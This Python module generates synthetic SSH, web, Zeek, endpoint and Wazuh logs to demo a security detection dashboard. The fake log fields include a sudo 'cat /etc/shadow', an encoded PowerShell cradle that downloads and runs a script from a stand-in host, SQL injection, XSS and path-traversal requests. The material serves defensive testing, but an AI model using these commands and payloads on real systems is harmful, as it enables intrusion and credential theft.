"""Realistic security log generator and attack scenario simulator."""

from __future__ import annotations

import random
from datetime import datetime, timedelta, timezone
from typing import Any


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).isoformat().replace("+00:00", "Z")


def _syslog_ts(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).strftime("%b %d %H:%M:%S")


def _clf_ts(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")


def scenario_brute_force(base_ts: datetime | None = None, ip: str = "192.168.1.45", host: str = "prod-ssh-01") -> list[str]:
    """Generate an SSH brute-force attack followed by a successful compromise."""
    t = base_ts or datetime.now(timezone.utc)
    lines: list[str] = []
    users = ["admin", "root", "deploy", "ubuntu", "root", "ops"]
    for i, u in enumerate(users):
        ts = t + timedelta(seconds=i * 8)
        lines.append(f"{_syslog_ts(ts)} {host} sshd[241{i}]: Failed password for {u} from {ip} port {50120 + i} ssh2")
    # Compromise login after brute force
    ts_ok = t + timedelta(seconds=len(users) * 8 + 4)
    lines.append(f"{_syslog_ts(ts_ok)} {host} sshd[2499]: Accepted password for deploy from {ip} port 50199 ssh2")
    # Post-compromise sudo
    ts_sudo = ts_ok + timedelta(seconds=12)
    lines.append(
        f"{_syslog_ts(ts_sudo)} {host} sudo:  deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash -c 'cat /etc/shadow'"
    )
    return lines


def scenario_powershell_malware(base_ts: datetime | None = None, ip: str = "10.0.0.25", host: str = "win-ws-14") -> list[dict[str, Any]]:
    """Generate suspicious encoded PowerShell execution and malware detection events."""
    t = base_ts or datetime.now(timezone.utc)
    return [
        {
            "timestamp": _iso(t),
            "source_type": "endpoint",
            "event_type": "process_create",
            "action": "process_started",
            "outcome": "success",
            "host": host,
            "user": "CORP\\m.chen",
            "src_ip": ip,
            "process_name": "powershell.exe",
            "command_line": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAwAC4AMgAuADkAMQAvAHMAdABhAGcAZQAxAC4AcABzADEAJwApAA==",
            "message": "Suspicious PowerShell execution with hidden window and encoded command",
            "tags": ["windows", "powershell"],
        },
        {
            "timestamp": _iso(t + timedelta(seconds=18)),
            "source_type": "endpoint",
            "event_type": "malware_alert",
            "action": "file_dropped",
            "outcome": "blocked",
            "host": host,
            "user": "CORP\\m.chen",
            "src_ip": ip,
            "dst_ip": "192.0.2.91",
            "process_name": "svchost_upd.exe",
            "file_hash": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "message": "Malware payload dropped in AppData\\Local\\Temp matching known ransomware hash",
            "tags": ["malware", "dropper", "endpoint"],
        },
    ]


def scenario_web_attack(base_ts: datetime | None = None, ip: str = "185.220.101.15") -> list[str]:
    """Generate Nginx SQL injection and path traversal web attack logs."""
    t = base_ts or datetime.now(timezone.utc)
    return [
        f'{ip} - - [{_clf_ts(t)}] "GET /api/users?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 500 1242 "-" "sqlmap/1.8"',
        f'{ip} - - [{_clf_ts(t + timedelta(seconds=9))}] "GET /search?q=<script>alert(1)</script> HTTP/1.1" 403 512 "-" "Mozilla/5.0"',
        f'{ip} - - [{_clf_ts(t + timedelta(seconds=16))}] "GET /assets/../../../../etc/passwd HTTP/1.1" 404 318 "-" "curl/8.4.0"',
    ]


def scenario_recon_port_scan(base_ts: datetime | None = None, ip: str = "203.0.113.77", target: str = "10.0.1.10") -> list[dict[str, Any]]:
    """Generate Zeek conn.log port scan and high-entropy DNS tunneling queries."""
    t = base_ts or datetime.now(timezone.utc)
    ports = [21, 22, 23, 80, 443, 445, 3306, 3389]
    events: list[dict[str, Any]] = [
        {
            "ts": (t + timedelta(seconds=i * 3)).timestamp(),
            "uid": f"Cscan{i:04d}",
            "id.orig_h": ip,
            "id.orig_p": 44000 + i,
            "id.resp_h": target,
            "id.resp_p": p,
            "proto": "tcp",
            "conn_state": "S0",
            "sensor": "zeek-dmz-01",
        }
        for i, p in enumerate(ports)
    ]
    events.append(
        {
            "ts": (t + timedelta(seconds=32)).timestamp(),
            "uid": "Cdns0099",
            "id.orig_h": "10.0.0.25",
            "id.orig_p": 53120,
            "id.resp_h": "8.8.8.8",
            "id.resp_p": 53,
            "proto": "udp",
            "query": "a9f8k2m7q4x1z6p3w8n5v2b7c9d4e6f1.update-telemetry-sync.example",
            "qtype_name": "TXT",
            "rcode_name": "NOERROR",
            "sensor": "zeek-dmz-01",
        }
    )
    return events


def scenario_c2_intel(base_ts: datetime | None = None, internal_ip: str = "172.16.5.10") -> list[dict[str, Any]]:
    """Generate outbound C2 beacon + Wazuh alert correlated with threat intel feed."""
    t = base_ts or datetime.now(timezone.utc)
    return [
        {
            "ts": t.timestamp(),
            "uid": "Cc2beacon01",
            "id.orig_h": internal_ip,
            "id.orig_p": 51920,
            "id.resp_h": "198.51.100.42",
            "id.resp_p": 8443,
            "proto": "tcp",
            "service": "ssl",
            "conn_state": "SF",
            "orig_bytes": 1480,
            "resp_bytes": 18200,
            "duration": 1.4,
            "sensor": "zeek-corp-01",
        },
        {
            "timestamp": _iso(t + timedelta(seconds=10)),
            "rule": {
                "id": "100201",
                "level": 12,
                "description": "Malware detected: suspicious outbound TLS beacon to known C2 relay",
                "groups": ["malware", "c2", "ids"],
                "mitre": {"id": ["T1071"], "tactic": ["Command and Control"]},
            },
            "agent": {"id": "007", "name": "srv-app-03", "ip": internal_ip},
            "decoder": {"name": "zeek-ids"},
            "data": {"srcip": internal_ip, "dstip": "198.51.100.42"},
            "full_log": f"Outbound beacon from {internal_ip} to 198.51.100.42:8443",
        },
    ]


def benign_background_events(count: int = 24, base_ts: datetime | None = None) -> list[str | dict[str, Any]]:
    """Generate realistic benign traffic so the engine demonstrates low false-positive rates."""
    t = base_ts or datetime.now(timezone.utc)
    records: list[str | dict[str, Any]] = []
    hosts = ["web-01", "web-02", "app-01", "db-01"]
    paths = ["/", "/health", "/api/v1/status", "/assets/app.css", "/docs", "/login"]
    users = ["alice", "bob", "ci-bot", "sre"]
    for i in range(count):
        ts = t - timedelta(minutes=random.randint(1, 1380))
        kind = i % 3
        if kind == 0:
            ip = f"10.10.{random.randint(1, 8)}.{random.randint(10, 220)}"
            path = random.choice(paths)
            records.append(f'{ip} - - [{_clf_ts(ts)}] "GET {path} HTTP/1.1" 200 {random.randint(200, 9400)} "-" "Mozilla/5.0"')
        elif kind == 1:
            host = random.choice(hosts)
            user = random.choice(users)
            records.append(f"{_syslog_ts(ts)} {host} sshd[12{i}]: Accepted publickey for {user} from 10.20.0.{random.randint(2, 40)} port {40000 + i} ssh2")
        else:
            records.append(
                {
                    "ts": ts.timestamp(),
                    "uid": f"Cben{i:04d}",
                    "id.orig_h": f"10.10.2.{random.randint(10, 99)}",
                    "id.orig_p": 50000 + i,
                    "id.resp_h": "10.10.1.5",
                    "id.resp_p": 443,
                    "proto": "tcp",
                    "service": "ssl",
                    "conn_state": "SF",
                    "orig_bytes": random.randint(400, 2500),
                    "resp_bytes": random.randint(1200, 14000),
                    "sensor": "zeek-corp-01",
                }
            )
    return records


SCENARIOS = {
    "brute_force": scenario_brute_force,
    "malware": scenario_powershell_malware,
    "web_attack": scenario_web_attack,
    "recon": scenario_recon_port_scan,
    "c2_intel": scenario_c2_intel,
}


def build_initial_seed_dataset() -> list[str | dict[str, Any]]:
    """Build a realistic 24-hour multi-scenario dataset for first-boot dashboard demo."""
    now = datetime.now(timezone.utc)
    records: list[str | dict[str, Any]] = []
    records.extend(benign_background_events(40, base_ts=now))
    # Spread scenarios across the past 20 hours for a realistic timeline curve
    offsets_and_calls = [
        (timedelta(hours=19), lambda ts: scenario_recon_port_scan(ts, ip="203.0.113.77")),
        (timedelta(hours=16), lambda ts: scenario_web_attack(ts, ip="185.220.101.15")),
        (timedelta(hours=13), lambda ts: scenario_brute_force(ts, ip="192.168.1.45", host="prod-ssh-01")),
        (timedelta(hours=9), lambda ts: scenario_powershell_malware(ts, ip="10.0.0.25", host="win-ws-14")),
        (timedelta(hours=6), lambda ts: scenario_c2_intel(ts, internal_ip="172.16.5.10")),
        (timedelta(hours=3, minutes=30), lambda ts: scenario_brute_force(ts, ip="198.51.100.42", host="bastion-01")),
        (timedelta(hours=1, minutes=20), lambda ts: scenario_web_attack(ts, ip="203.0.113.77")),
        (timedelta(minutes=25), lambda ts: scenario_powershell_malware(ts, ip="10.0.0.25", host="win-ws-14")),
    ]
    for delta, builder in offsets_and_calls:
        records.extend(builder(now - delta))
    return records
